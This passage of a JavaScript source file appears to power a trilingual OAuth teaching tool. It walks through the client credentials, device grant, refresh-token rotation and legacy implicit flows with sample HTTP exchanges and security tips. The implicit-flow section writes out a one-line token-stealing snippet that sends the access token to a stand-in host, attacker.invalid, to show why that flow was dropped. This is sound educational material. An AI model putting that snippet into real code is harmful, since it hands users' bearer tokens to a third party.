        {
          from: 'client', to: 'as', channel: 'back',
          title: t(
            'Step 2 · Direct Back-Channel POST /token',
            'Step 2 · 純後端通道直連 POST /token',
            'Step 2 · 纯后端通道直连 POST /token'
          ),
          desc: t(
            'The service authenticates directly against the Authorization Server’s /token endpoint over TLS (or mTLS) requesting narrow least-privilege scopes.',
            '後端服務經由 TLS（或雙向 mTLS）直接向授權伺服器的 /token 端點請求最小必要權限（least-privilege scopes）。',
            '后端服务经由 TLS（或双向 mTLS）直接向授权服务器的 /token 端点申请最小必要权限（least-privilege scopes）。'
          ),
          req: `POST /token HTTP/1.1\nHost: auth.example.com\nContent-Type: application/x-www-form-urlencoded\n\ngrant_type=client_credentials\n&client_assertion_type=urn:ietf:params:oauth:client-assertion-type:jwt-bearer\n&client_assertion=eyJhbGciOiJFUzI1NiJ9...\n&scope=invoices:write`,
          res: `AUTH SERVER CHECKS:\n✓ Signature matches billing-worker-01 registered public key\n✓ jti not replayed within 60s window\n✓ Requested scope "invoices:write" is allowed for this client`,
          sec: t(
            'Scope M2M clients tightly per microservice — avoid wildcard admin scopes.',
            '每個微服務應配置最小化的獨立 Scope，避免濫用全域管理權限。',
            '每个微服务应配置最小化的独立 Scope，避免滥用全局管理权限。'
          )
        },
        {
          from: 'as', to: 'client', channel: 'back',
          title: t(
            'Step 3 · Short-Lived Access Token Issued (NO Refresh Token!)',
            'Step 3 · 核發短效 Access Token（依規範不發 Refresh Token！）',
            'Step 3 · 签发短效 Access Token（按规范不发 Refresh Token！）'
          ),
          desc: t(
            'The Authorization Server returns an access_token. Crucially, RFC 6749 §4.4.3 & OAuth 2.1 specify that a refresh_token SHOULD NOT be included — the confidential client already holds credentials to request a fresh token whenever this one expires.',
            '授權伺服器回傳短效 access_token。關鍵規範（RFC 6749 §4.4.3 與 OAuth 2.1）：此流程「不應」核發 refresh_token，因為機密用戶端本來就持有憑證，過期時直接重新呼叫 /token 即可。',
            '授权服务器返回短效 access_token。关键规范（RFC 6749 §4.4.3 与 OAuth 2.1）：此流程「不应」签发 refresh_token，因为机密客户端本来就持有凭据，过期时直接重新请求 /token 即可。'
          ),
          req: `HTTP/1.1 200 OK\nContent-Type: application/json\nCache-Control: no-store\n\n{\n  "access_token": "eyJhbGciOiJFUzI1NiJ9...",\n  "token_type": "Bearer",\n  "expires_in": 1800,\n  "scope": "invoices:write"\n}`,
          res: `SERVICE CACHE POLICY:\n• Cache token in memory until (expires_in - 60s).\n• Notice sub === client_id ("billing-worker-01") —\n  there is no human user identity inside this token.`,
          sec: t(
            'Combining Client Credentials with mTLS (RFC 8705) binds the access token to the service’s X.509 client certificate (cnf.x5t#S256).',
            '將 Client Credentials 結合 mTLS（RFC 8705）可把 Access Token 綁定至微服務的 X.509 憑證指紋（cnf.x5t#S256），連在內網被攔截都無法盜用。',
            '将 Client Credentials 结合 mTLS（RFC 8705）可将 Access Token 绑定至微服务的 X.509 证书指纹（cnf.x5t#S256），即便内网被截获也无法盗用。'
          )
        },
        {
          from: 'client', to: 'rs', channel: 'back',
          title: t(
            'Step 4 · Authenticated Service-to-Service API Call',
            'Step 4 · 攜帶 Token 執行微服務間受保護 API 呼叫',
            'Step 4 · 携带 Token 执行微服务间受保护 API 调用'
          ),
          desc: t(
            'The billing worker sends the access_token in the Authorization header to the Resource Server, which verifies signature, aud, exp, and scope before executing the mutation.',
            '計費服務於 Authorization 標頭夾帶 access_token 呼叫資源伺服器；資源伺服器驗章並檢查 aud、exp 與 invoices:write 權限後執行寫入。',
            '计费服务在 Authorization 请求头携带 access_token 调用资源服务器；资源服务器验签并校验 aud、exp 与 invoices:write 权限后执行写入。'
          ),
          req: `POST /v1/invoices HTTP/1.1\nHost: billing-api.internal\nAuthorization: Bearer eyJhbGciOiJFUzI1NiJ9...\nContent-Type: application/json\n\n{ "account_id": "acct_88", "amount_cents": 4900 }`,
          res: `HTTP/1.1 201 Created\nContent-Type: application/json\n\n{ "invoice_id": "inv_2026_00941", "status": "issued" }`,
          sec: t(
            'Always enforce aud (audience) on Resource Servers so a token minted for API-A cannot be replayed against API-B.',
            '資源伺服器務必強制驗證 aud（目標受眾），防止為 API-A 核發的 Token 被跨服務重放到 API-B。',
            '资源服务器务必强制校验 aud（目标受众），防止为 API-A 签发的 Token 被跨服务重放到 API-B。'
          )
        }
      ],
      device: [
        {
          from: 'client', to: 'as', channel: 'back',
          title: t(
            'Step 1 · Smart TV / CLI Requests Device Code (RFC 8628)',
            'Step 1 · 智慧電視／無頭 CLI 申請裝置授權碼 (RFC 8628)',
            'Step 1 · 智能电视／无头 CLI 申请设备授权码 (RFC 8628)'
          ),
          desc: t(
            'Input-constrained devices (Smart TVs, IoT hubs, SSH CLI tools) have no local browser or easy keyboard. The device starts by calling POST /device_authorization on the Authorization Server.',
            '輸入受限裝置（智慧電視、IoT 裝置、遠端 SSH CLI 工具）沒有本機瀏覽器或方便輸入密碼的鍵盤。裝置會先以 Back-Channel 呼叫授權伺服器的 POST /device_authorization。',
            '输入受限设备（智能电视、IoT 设备、远程 SSH CLI 工具）没有本地浏览器或方便输密码的键盘。设备会先经由后端通道调用授权服务器的 POST /device_authorization。'
          ),
          req: `POST /device_authorization HTTP/1.1\nHost: auth.example.com\nContent-Type: application/x-www-form-urlencoded\n\nclient_id=smart_tv_app_09&scope=stream:play`,
          res: `HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\n  "device_code": "GmRhmhcxhwAzkoEqiMEg_DnyEysNkuNhszIySk9eS",\n  "user_code": "WDJB-MJHT",\n  "verification_uri": "https://auth.example.com/device",\n  "verification_uri_complete": "https://auth.example.com/device?user_code=WDJB-MJHT",\n  "expires_in": 600,\n  "interval": 5\n}`,
          sec: t(
            'device_code is a high-entropy secret kept strictly on the TV/CLI; user_code is a short human-typable code shown on screen.',
            'device_code 是高熵秘密，僅保留在裝置記憶體中；user_code 則是方便人類輸入的短碼，顯示在電視或終端機畫面上。',
            'device_code 是高熵秘密，仅保留在设备内存中；user_code 则是方便人类输入的短码，展示在电视或终端屏幕上。'
          )
        },
        {
          from: 'client', to: 'ua', channel: 'front',
          title: t(
            'Step 2 · Device Displays Short URL / QR Code & Human user_code',
            'Step 2 · 裝置畫面顯示驗證網址／QR Code 與 8 碼 user_code',
            'Step 2 · 设备屏幕展示验证网址／二维码与 8 位 user_code'
          ),
          desc: t(
            'The Smart TV or CLI prints the verification_uri (or renders a QR code for verification_uri_complete) alongside WDJB-MJHT, instructing the user to open it on their phone or laptop.',
            '電視或 CLI 在畫面印出驗證網址（或內含 verification_uri_complete 的 QR Code）與 WDJB-MJHT，請使用者拿出手機或筆電瀏覽器開啟驗證頁。',
            '电视或 CLI 在屏幕打印验证网址（或含 verification_uri_complete 的二维码）与 WDJB-MJHT，请用户使用手机或笔记本浏览器打开验证页。'
          ),
          req: `┌──────────────────────────────────────────┐\n│  Visit: https://auth.example.com/device  │\n│  Enter code:   W D J B - M J H T         │\n│  (Expires in 10 minutes)                 │\n└──────────────────────────────────────────┘`,
          res: `USER ACTION ON SECONDARY DEVICE:\n• User opens https://auth.example.com/device on phone\n• Meanwhile, the TV starts polling POST /token every 5s.`,
          sec: t(
            'Device Grant is a known remote-phishing target (attackers send victims a real user_code). Always display clear warnings and device location/IP on the confirmation screen.',
            'Device Grant 常遭遠端釣魚濫用（攻擊者將自己申請的 user_code 騙受害者輸入）。驗證頁務必清楚標示裝置類型與警告「切勿輸入他人傳來的代碼」。',
            'Device Grant 常被远程钓鱼滥用（攻击者诱骗受害者输入自己申请的 user_code）。验证页务必清晰展示设备信息并警示「切勿输入他人发来的代码」。'
          )
        },
        {
          from: 'client', to: 'as', channel: 'back',
          title: t(
            'Step 3 · Device Polls /token → Receives authorization_pending / slow_down',
            'Step 3 · 裝置定時輪詢 /token → 收到 authorization_pending 或 slow_down',
            'Step 3 · 设备定时轮询 /token → 收到 authorization_pending 或 slow_down'
          ),
          desc: t(
            'While the user is still typing on their phone, the TV polls POST /token every interval seconds (e.g., 5s). The AS replies 400 authorization_pending until approved. If the TV polls too fast, the AS returns slow_down — requiring the client to add +5 seconds to its interval!',
            '在使用者還沒於手機完成登入前，裝置每隔 interval 秒（如 5 秒）輪詢 POST /token。授權伺服器回傳 400 authorization_pending；若輪詢過快，伺服器回傳 slow_down，依 RFC 8628 規定用戶端必須把間隔再加 5 秒！',
            '在用户尚未于手机完成登录前，设备每隔 interval 秒（如 5 秒）轮询 POST /token。授权服务器返回 400 authorization_pending；若轮询过快，服务端返回 slow_down，按 RFC 8628 规定客户端必须将间隔再增加 5 秒！'
          ),
          req: `POST /token HTTP/1.1\nHost: auth.example.com\nContent-Type: application/x-www-form-urlencoded\n\ngrant_type=urn:ietf:params:oauth:grant-type:device_code\n&device_code=GmRhmhcxhwAzkoEqiMEg_DnyEysNkuNhszIySk9eS\n&client_id=smart_tv_app_09`,
          res: `HTTP/1.1 400 Bad Request\nContent-Type: application/json\n\n{\n  "error": "authorization_pending"\n}\n# Other RFC 8628 polling errors:\n# "slow_down" (+5s backoff) | "access_denied" | "expired_token"`,
          sec: t(
            'Always stop polling immediately upon access_denied or expired_token and honor slow_down strictly.',
            '收到 access_denied 或 expired_token 時必須立即停止輪詢，並嚴格遵守 slow_down 退避策略。',
            '收到 access_denied 或 expired_token 时必须立即停止轮询，并严格遵守 slow_down 退避策略。'
          )
        },
        {
          from: 'ua', to: 'as', channel: 'front',
          title: t(
            'Step 4 · User Authenticates & Approves WDJB-MJHT on Phone Browser',
            'Step 4 · 使用者於手機瀏覽器完成登入並核准 WDJB-MJHT',
            'Step 4 · 用户在手机浏览器完成登录并批准 WDJB-MJHT'
          ),
          desc: t(
            'On their phone (which already has Passkeys / MFA / password manager!), the user logs into auth.example.com, confirms WDJB-MJHT matches their TV screen, and clicks Approve.',
            '使用者在已有 Passkey／密碼管理器與 MFA 的手機上登入 auth.example.com，核對 WDJB-MJHT 與電視畫面一致後按下核准。',
            '用户在已有 Passkey／密码管理器与 MFA 的手机上登录 auth.example.com，核对 WDJB-MJHT 与电视屏幕一致后点击批准。'
          ),
          req: `POST /device/approve HTTP/1.1\nHost: auth.example.com\nCookie: __Host-as_session=eyJ...\n\nuser_code=WDJB-MJHT&decision=approve`,
          res: `AUTH SERVER UPDATES DEVICE RECORD:\n• device_code GmRhm... → status = "APPROVED"\n• Bound to sub="user_99182", scope="stream:play"\n• Phone displays: "Success! You may close this tab."`,
          sec: t(
            'Full MFA and WebAuthn/Passkeys work seamlessly on the phone without the Smart TV ever needing biometric hardware.',
            '智慧電視無需內建指紋或 Passkey 硬體，就能借由手機瀏覽器享受最完整的強認證保護。',
            '智能电视无需内置指纹或 Passkey 硬件，就能借由手机浏览器享受最完整的强认证保护。'
          )
        },
        {
          from: 'as', to: 'client', channel: 'back',
          title: t(
            'Step 5 · Next Poll Succeeds → Access & Refresh Tokens Issued to Device',
            'Step 5 · 下一次輪詢成功 → 核發 Access Token 與 Refresh Token 給裝置',
            'Step 5 · 下一次轮询成功 → 向设备签发 Access Token 与 Refresh Token'
          ),
          desc: t(
            'On the next 5-second poll, the Authorization Server sees the approved device_code, marks it consumed, and delivers the tokens directly over TLS.',
            '下一次 5 秒輪詢到達時，授權伺服器發現該 device_code 已獲核准，立刻標記失效並經由 TLS 直接回傳 Token。',
            '下一次 5 秒轮询到达时，授权服务器发现该 device_code 已获批准，立即作废并经由 TLS 直接返回 Token。'
          ),
          req: `POST /token HTTP/1.1\nHost: auth.example.com\n\ngrant_type=urn:ietf:params:oauth:grant-type:device_code\n&device_code=GmRhmhcxhwAzkoEqiMEg_DnyEysNkuNhszIySk9eS\n&client_id=smart_tv_app_09`,
          res: `HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\n  "access_token": "eyJhbGciOiJFUzI1NiJ9...",\n  "token_type": "Bearer",\n  "expires_in": 3600,\n  "refresh_token": "rt_tv_881a...",\n  "scope": "stream:play"\n}`,
          sec: t(
            'Store the issued refresh token in encrypted OS storage and rotate it on every refresh.',
            '裝置端應將 Refresh Token 存入加密儲存區，並於每次換票時進行輪換。',
            '设备端应将 Refresh Token 存入加密存储区，并在每次换票时进行轮换。'
          )
        },
        {
          from: 'client', to: 'rs', channel: 'back',
          title: t(
            'Step 6 · Device Streams Protected Content from Resource Server',
            'Step 6 · 裝置攜帶 Access Token 呼叫資源伺服器播放內容',
            'Step 6 · 设备携带 Access Token 调用资源服务器播放内容'
          ),
          desc: t(
            'The Smart TV uses its access_token to call the streaming API — zero passwords ever touched the TV remote.',
            '智慧電視持 access_token 存取串流 API，整個登入過程從未在電視遙控器上輸入過任何密碼。',
            '智能电视持 access_token 访问流媒体 API，整个登录过程从未在电视遥控器上输入过任何密码。'
          ),
          req: `GET /v1/streams/4k-manifest HTTP/1.1\nHost: media-api.example.com\nAuthorization: Bearer eyJhbGciOiJFUzI1NiJ9...`,
          res: `HTTP/1.1 200 OK\nContent-Type: application/json\n\n{ "stream_url": "https://cdn.example.com/...", "quality": "4K" }`,
          sec: t(
            'Users can revoke individual TV sessions anytime from their account security dashboard without changing their password.',
            '使用者隨時可在帳號安全後台單獨撤銷某台電視的授權，完全不必更改主密碼。',
            '用户随时可在账号安全后台单独撤销某台电视的授权，完全无需更改主密码。'
          )
        }
      ],
      rotation: [
        {
          from: 'as', to: 'client', channel: 'back',
          title: t(
            'Step 1 · Initial Issuance: Refresh Token Family #F-901 Starts with RT_1',
            'Step 1 · 初始核發：建立 Refresh Token 家族 #F-901，發出第 1 代 RT_1',
            'Step 1 · 初始签发：建立 Refresh Token 家族 #F-901，签发第 1 代 RT_1'
          ),
          desc: t(
            'A public client (e.g., mobile app or SPA) finishes Auth Code + PKCE and receives AT_1 + RT_1. The Authorization Server records RT_1 as the single active token in Token Family #F-901.',
            '公開型用戶端（如手機 App 或 SPA）完成 Auth Code + PKCE 後取得 AT_1 與 RT_1。授權伺服器為這次授權建立家族編號 #F-901，標記目前唯一有效世代為 RT_1。',
            '公开客户端（如移动 App 或 SPA）完成 Auth Code + PKCE 后取得 AT_1 与 RT_1。授权服务器为此次授权建立家族编号 #F-901，标记当前唯一有效世代为 RT_1。'
          ),
          req: `# Auth Server Token Family Ledger (#F-901):\n{\n  "family_id": "F-901",\n  "user": "user_99182",\n  "active_rt": "RT_1",\n  "rotated_used": [],\n  "revoked": false\n}`,
          res: `ISSUED TO LEGITIMATE CLIENT:\n• access_token  = AT_1 (15m)\n• refresh_token = RT_1 (one-time-use)`,
          sec: t(
            'OAuth 2.1 mandates that every public-client refresh token is either sender-constrained (DPoP/mTLS) OR one-time-use rotated.',
            'OAuth 2.1 強制公開用戶端的 Refresh Token 必須採「發送者綁定」或「一次性輪換」，杜絕長期靜態 RT 外洩後無聲無息被永久盜用。',
            'OAuth 2.1 强制公开客户端的 Refresh Token 必须采用「发送者绑定」或「一次性轮换」，杜绝长期静态 RT 泄露后被悄无声息永久盗用。'
          )
        },
        {
          from: 'ua', to: 'client', channel: 'danger',
          title: t(
            'Step 2 · Compromise! Attacker Exfiltrates RT_1 (XSS / Malware / Backup Leak)',
            'Step 2 · 遭竊！攻擊者透過 XSS、惡意套件或備份外洩偷走 RT_1',
            'Step 2 · 被窃！攻击者通过 XSS、恶意依赖或备份泄露偷走 RT_1'
          ),
          desc: t(
            'Suppose a compromised browser script or device backup leak silently copies RT_1. Now BOTH the legitimate user and the attacker hold a copy of RT_1.',
            '假設瀏覽器遭遇 XSS 或裝置備份外洩，攻擊者偷偷複製了一份 RT_1。此刻「合法用戶」與「攻擊者」手上同時各有一份 RT_1。',
            '假设浏览器遭遇 XSS 或设备备份泄露，攻击者悄悄复制了一份 RT_1。此刻「合法用户」与「攻击者」手中同时各有一份 RT_1。'
          ),
          req: `# Attacker steals RT_1 silently:\nattacker_copy = "RT_1"\nlegitimate_copy = "RT_1"\n\n# Neither the user nor the Auth Server knows yet!`,
          res: `RISK IN BARE OAUTH 2.0 (WITHOUT ROTATION):\n• If RT_1 were reusable for 30 days, the attacker could\n  mint fresh access tokens for a month completely undetected!`,
          sec: t(
            'Rotation turns a silent theft into a guaranteed race-condition alarm the moment the second party tries to use RT_1.',
            '輪換機制的核心威力：把「無聲的憑證竊盜」變成「必響的警報器」——只要兩邊有第二個人拿 RT_1 來換票，就會立刻觸發重用偵測。',
            '轮换机制的核心威力：把「无声的凭据窃盗」变成「必响的警报器」——只要双方中第二个人拿 RT_1 来换票，就会立刻触发重用检测。'
          )
        },
        {
          from: 'client', to: 'as', channel: 'back',
          title: t(
            'Step 3 · Legitimate Client Refreshes → RT_1 Rotated to RT_2',
            'Step 3 · 合法用戶端正常換票 → RT_1 作廢並輪換為 RT_2',
            'Step 3 · 合法客户端正常换票 → RT_1 作废并轮换为 RT_2'
          ),
          desc: t(
            '15 minutes later, AT_1 expires. The legitimate client sends RT_1 to POST /token. The AS checks that RT_1 is currently active, marks RT_1 as USED, and issues AT_2 + RT_2.',
            '15 分鐘後 AT_1 過期，合法用戶端拿 RT_1 呼叫 POST /token。授權伺服器確認 RT_1 為當前有效世代，立即將 RT_1 移入「已使用清單」，並核發新一代 AT_2 與 RT_2。',
            '15 分钟后 AT_1 过期，合法客户端持 RT_1 调用 POST /token。授权服务器确认 RT_1 为当前有效世代，立即将 RT_1 移入「已使用列表」，并签发新一代 AT_2 与 RT_2。'
          ),
          req: `POST /token HTTP/1.1\nHost: auth.example.com\n\ngrant_type=refresh_token&refresh_token=RT_1&client_id=spa_public_01`,
          res: `HTTP/1.1 200 OK\n{ "access_token": "AT_2", "refresh_token": "RT_2" }\n\n# Ledger #F-901 UPDATED:\n• active_rt    = "RT_2"\n• rotated_used = ["RT_1"]   <-- TRAP ARMED!`,
          sec: t(
            'Note the symmetry: even if the attacker had used RT_1 first, the legitimate client’s refresh 15 minutes later would trigger the exact same reuse alarm!',
            '注意此機制的對稱美學：就算攻擊者搶先拿 RT_1 換走 RT_2，15 分鐘後合法用戶端拿 RT_1 換票時一樣會觸發警報，照樣把攻擊者的 RT_2 一網打盡！',
            '注意该机制的对称美学：即便攻击者抢先拿 RT_1 换走 RT_2，15 分钟后合法客户端拿 RT_1 换票时同样会触发警报，照样把攻击者的 RT_2 一网打尽！'
          )
        },
        {
          from: 'ua', to: 'as', channel: 'danger',
          title: t(
            'Step 4 · REUSE DETECTED! Attacker Replays Already-Spent RT_1',
            'Step 4 · 觸發重用警報！攻擊者重送已作廢的 RT_1',
            'Step 4 · 触发重用警报！攻击者重放已作废的 RT_1'
          ),
          desc: t(
            'The attacker now attempts to redeem their stolen copy of RT_1 at POST /token. The Authorization Server finds RT_1 inside rotated_used — cryptographic proof that a refresh token was leaked!',
            '攻擊者拿偷來的 RT_1 嘗試向 POST /token 換票。授權伺服器一查帳本，發現 RT_1 竟然出現在 rotated_used（已耗用世代）裡——這在數學上證明該 RT 已被外洩複製！',
            '攻击者持窃取的 RT_1 尝试向 POST /token 换票。授权服务器检索账本，发现 RT_1 出现在 rotated_used（已耗用世代）中——这直接证明该 RT 已被泄露复制！'
          ),
          req: `# Attacker replays stolen RT_1:\nPOST /token HTTP/1.1\nHost: auth.example.com\n\ngrant_type=refresh_token&refresh_token=RT_1&client_id=spa_public_01`,
          res: `HTTP/1.1 400 Bad Request\nContent-Type: application/json\n\n{ "error": "invalid_grant" }\n\n🚨 ALARM: RT_1 FOUND IN rotated_used FOR FAMILY #F-901!\n→ IMMEDIATE ACTION: REVOKE ENTIRE FAMILY #F-901 (INCLUDING RT_2)!`,
          sec: t(
            'Just rejecting RT_1 is NOT enough — if the attacker had been first, the attacker would hold RT_2! You MUST invalidate the entire family #F-901.',
            '單純拒絕 RT_1 並不夠——萬一搶先一步的是攻擊者，攻擊者手上就有 RT_2！因此必須立刻「整族連坐撤銷」整個 #F-901（連同 RT_2 一併作廢）。',
            '仅拒绝 RT_1 是不够的——万一抢先一步的是攻击者，攻击者手里就有 RT_2！因此必须立刻「整族连坐吊销」整个 #F-901（连同 RT_2 一并作废）。'
          )
        },
        {
          from: 'as', to: 'client', channel: 'back',
          title: t(
            'Step 5 · Family #F-901 Revoked — Attacker Locked Out, User Prompted to Re-Auth',
            'Step 5 · 家族 #F-901 全數撤銷 — 攻擊者遭鎖出，合法用戶重新登入止血',
            'Step 5 · 家族 #F-901 全部吊销 — 攻击者被锁出，合法用户重新登录止损'
          ),
          desc: t(
            'Both RT_1 and RT_2 are permanently dead, security telemetry logs an anomaly event, and the legitimate user simply re-authenticates cleanly on the next refresh.',
            'RT_1 與 RT_2 全數永久作廢，安全日誌記下異常入侵事件；攻擊者徹底失去存取權，合法用戶只需在下一次續期時重新驗證身分即可安全恢復。',
            'RT_1 与 RT_2 全部永久作废，安全日志记录异常入侵事件；攻击者彻底失去访问权，合法用户只需在下一次续期时重新认证即可安全恢复。'
          ),
          req: `# Ledger #F-901 FINAL STATE:\n{\n  "family_id": "F-901",\n  "active_rt": null,\n  "revoked": true,\n  "reason": "refresh_token_reuse_detected"\n}`,
          res: `OUTCOME:\n✓ Attacker permanently locked out\n✓ Compromise window bounded to <= 1 access_token TTL (5–15 min)\n✓ Audit alert emitted for SOC / user notification`,
          sec: t(
            'For flaky mobile networks (where a client drops the HTTP response containing RT_2), use a tiny grace window (e.g., 3–10s) ONLY if the exact same client retries before revoking, or better yet, adopt DPoP sender-constraining!',
            '實務提示：行動網路斷線重送可能導致誤判，部分 IdP 會設計極短寬限期（如 3–10 秒內同端點重試）；若想徹底消除誤判且防盜用，最佳解仍是搭配 DPoP／mTLS 發送者綁定！',
            '实战提示：移动网络断线重试可能导致误判，部分 IdP 会设置极短宽限期（如 3–10 秒内同端重试）；若想彻底消除误判并防盗用，最佳解仍是结合 DPoP／mTLS 发送者绑定！'
          )
        }
      ],
      implicit: [
        {
          from: 'ua', to: 'as', channel: 'front',
          title: t(
            'Step 1 · Legacy OAuth 2.0 Implicit Request (response_type=token — REMOVED IN 2.1!)',
            'Step 1 · 舊版 OAuth 2.0 隱式請求（response_type=token — OAuth 2.1 已刪除！）',
            'Step 1 · 旧版 OAuth 2.0 隐式请求（response_type=token — OAuth 2.1 已删除！）'
          ),
          desc: t(
            'Invented in 2012 before browsers supported CORS cleanly, the Implicit Grant asked the Authorization Server to skip the authorization code and hand an access_token straight back in the browser redirect URL.',
            '2012 年瀏覽器對 CORS 支援尚未成熟，當時的隱式授權要求授權伺服器跳過授權碼與後端通道，直接透過瀏覽器重導向把 access_token 塞在網址裡交還給前端。',
            '2012 年浏览器对 CORS 支持尚未成熟，当时的隐式授权要求授权服务器跳过授权码与后端通道，直接通过浏览器重定向把 access_token 塞在 URL 里交还前端。'
          ),
          req: `GET /authorize?\n  response_type=token   # <-- BANNED IN OAUTH 2.1!\n  &client_id=legacy_spa\n  &redirect_uri=https://spa.example.com/cb\n  &scope=account:write\n  &state=abc123 HTTP/1.1\nHost: auth.example.com`,
          res: `IN OAUTH 2.1 (DRAFT-17):\nHTTP/1.1 400 Bad Request\n→ error=unsupported_response_type\n  ("response_type=token" is permanently removed!)`,
          sec: t(
            'Never use response_type=token in any new or maintained app. Migrate immediately to Auth Code + PKCE (or BFF per RFC 10017).',
            '任何新舊專案都絕不可再使用 response_type=token，請立即遷移至 Authorization Code + PKCE（高敏場景採用 RFC 10017 BFF 架構）。',
            '任何新旧项目都绝不可再使用 response_type=token，请立即迁移至 Authorization Code + PKCE（高敏场景采用 RFC 10017 BFF 架构）。'
          )
        },
        {
          from: 'as', to: 'ua', channel: 'danger',
          title: t(
            'Step 2 · RAW ACCESS TOKEN DUMPED IN URL #FRAGMENT!',
            'Step 2 · 原始 Access Token 直接裸奔暴露在瀏覽器網址 #fragment！',
            'Step 2 · 原始 Access Token 直接裸奔暴露在浏览器地址 #fragment！'
          ),
          desc: t(
            'The Authorization Server redirects the browser with the live access_token right inside the URL fragment (#access_token=...). There is NO back-channel, NO PKCE proof, and NO way for the AS to verify the receiver.',
            '授權伺服器直接把「可以直接呼叫 API 的活生生 access_token」塞在重導向網址的 #fragment 中回傳。整個過程沒有後端通道、沒有 PKCE 證明，伺服器也完全無法驗證收件者。',
            '授权服务器直接把「可直接调用 API 的真实 access_token」塞在重定向 URL 的 #fragment 中返回。全程没有后端通道、没有 PKCE 证明，服务端也完全无法验证接收者。'
          ),
          req: `HTTP/1.1 302 Found\nLocation: https://spa.example.com/cb#\n  access_token=eyJhbGciOiJFUzI1NiJ9.LIVE_BEARER_TOKEN...\n  &token_type=Bearer\n  &expires_in=3600\n  &state=abc123`,
          res: `IMMEDIATE EXPOSURE SURFACES:\n1. Browser History & Synced Cloud Tabs record the full URL!\n2. Browser Extensions & third-party analytics JS read window.location.hash!\n3. Open Redirector on spa.example.com forwards #fragment straight to evil.com!\n4. Zero sender verification — attacker can also INJECT their own token!`,
          sec: t(
            'Unlike an authorization code (which is useless without code_verifier), a leaked #access_token works IMMEDIATELY against every API!',
            '授權碼被偷沒有 code_verifier 只是廢紙；但 #access_token 一旦外洩，攻擊者「立刻」就能直接呼叫所有 API！',
            '授权码被偷没有 code_verifier 只是废纸；但 #access_token 一旦泄露，攻击者「立刻」就能直接调用所有 API！'
          )
        },
        {
          from: 'ua', to: 'client', channel: 'danger',
          title: t(
            'Step 3 · Malicious Script or Open Redirector Harvests the Live Token',
            'Step 3 · 惡意腳本、瀏覽器擴充功能或 Open Redirector 輕鬆收割 Token',
            'Step 3 · 恶意脚本、浏览器扩展或 Open Redirector 轻松收割 Token'
          ),
          desc: t(
            'Because JavaScript must read window.location.hash to parse the token, any analytics tag, XSS snippet, browser extension, or redirect chain on the page harvests the raw Bearer token in one line of code.',
            '由於前端 JS 必須讀取 window.location.hash 解析 Token，頁面上的任何第三方追蹤碼、XSS、擴充功能或站內重導漏洞，只要一行程式碼就能把活生生的 Bearer Token 整包偷走。',
            '由于前端 JS 必须读取 window.location.hash 解析 Token，页面上的任何第三方统计脚本、XSS、浏览器扩展或站内跳转漏洞，只需一行代码就能将真实的 Bearer Token 全部窃走。'
          ),
          req: `// One-line exfiltration by any script or extension:\nconst token = new URLSearchParams(location.hash.slice(1)).get('access_token');\nfetch('https://attacker.invalid/collect?t=' + encodeURIComponent(token));`,
          res: `NO REFRESH TOKEN ALLOWED EITHER:\n• Implicit forbade refresh tokens, forcing SPAs to use\n  fragile hidden-iframe silent polling (which modern\n  browsers now block via third-party cookie restrictions!).`,
          sec: t(
            'Modern browsers block third-party cookies (ITP / Storage Partitioning), so Implicit silent-iframe renewal is broken on top of being insecure.',
            '現代瀏覽器封鎖第三方 Cookie 後，隱式流程依賴隱藏 iframe 靜默續期的機制也已全面失效——既不安全又不可靠。',
            '现代浏览器封锁第三方 Cookie 后，隐式流程依赖隐藏 iframe 静默续期的机制也已全面失效——既不安全又不可靠。'
          )
        },
        {
          from: 'client', to: 'rs', channel: 'danger',
          title: t(
            'Step 4 · Replay & Access Token Injection (Zero Defense)',
            'Step 4 · 遭竊重放與 Access Token 注入（毫無防禦力）',
            'Step 4 · 被窃重放与 Access Token 注入（毫无防御力）'
          ),
          desc: t(
            'The attacker replays the stolen Bearer token directly against api.example.com — OR injects an attacker-controlled access token into the victim’s SPA so the victim uploads private data into the attacker’s account.',
            '攻擊者拿偷來的 Bearer Token 直接暢通無阻地存取 api.example.com；甚至反向把自己的 Token 注入受害者的 SPA，誘騙受害者把機密資料上傳到攻擊者帳號裡。',
            '攻击者持窃取的 Bearer Token 直接畅通无阻地访问 api.example.com；甚至反向把自己的 Token 注入受害者的 SPA，诱骗受害者把机密数据上传到攻击者账号中。'
          ),
          req: `GET /v1/account/export HTTP/1.1\nHost: api.example.com\nAuthorization: Bearer eyJhbGciOiJFUzI1NiJ9.STOLEN_TOKEN...`,
          res: `HTTP/1.1 200 OK   <-- FULL ACCOUNT COMPROMISE\n\nVERDICT: Permanently removed in OAuth 2.1 (draft-ietf-oauth-v2-1)\n         and deprecated by RFC 9700 §2.1.2.`,
          sec: t(
            'Switch to Authorization Code + PKCE (S256), and for sensitive web apps adopt the RFC 10017 Backend-For-Frontend (BFF) pattern so browsers never touch OAuth tokens at all.',
            '唯一正解：改用 Authorization Code + PKCE（S256）；若是高安全網站，請採納 RFC 10017 的 BFF 架構，讓瀏覽器徹底零接觸 OAuth Token。',
            '唯一正解：改用 Authorization Code + PKCE（S256）；若是高安全网站，请采纳 RFC 10017 的 BFF 架构，让浏览器彻底零接触 OAuth Token。'
          )
        }
      ]
    };
  }

  function getThreats(lang) {
    const isHant = lang === 'zh-hant';
    const isHans = lang === 'zh-hans';
    const t = (en, hant, hans) => (isHant ? hant : isHans ? hans : en);

    return {
      intercept: {
        step: t('Step 4 → Step 6 (Callback to /token)', 'Step 4 → Step 6（回調至 /token 換票）', 'Step 4 → Step 6（回调至 /token 换票）'),
        o20Title: t('Malicious App Steals code & Redeems It Directly', '惡意 App 攔截授權碼後直接換出 Token', '恶意 App 截获授权码后直接换出 Token'),
        o20Body: t(
          'On mobile OSes, a malicious app can register the same custom URI scheme (myapp://cb) as a public native client. When the AS redirects back with ?code=Splx..., the attacker grabs code and POSTs it to /token — with no client_secret and no PKCE, the AS blindly issues an access_token!',
          '在手機作業系統中，惡意 App 可搶註與正版 App 相同的自訂 URI Scheme（myapp://cb）。當授權伺服器回調 ?code=Splx... 時，惡意 App 攔下授權碼直接 POST 到 /token——由於公開用戶端沒有 client_secret，裸跑 OAuth 2.0 會乖乖核發 Access Token！',
          '在移动操作系统中，恶意 App 可抢注与正版 App 相同的自定义 URI Scheme（myapp://cb）。当授权服务器回调 ?code=Splx... 时，恶意 App 截获授权码直接 POST 到 /token——由于公开客户端没有 client_secret，裸跑 OAuth 2.0 会直接签发 Access Token！'
        ),
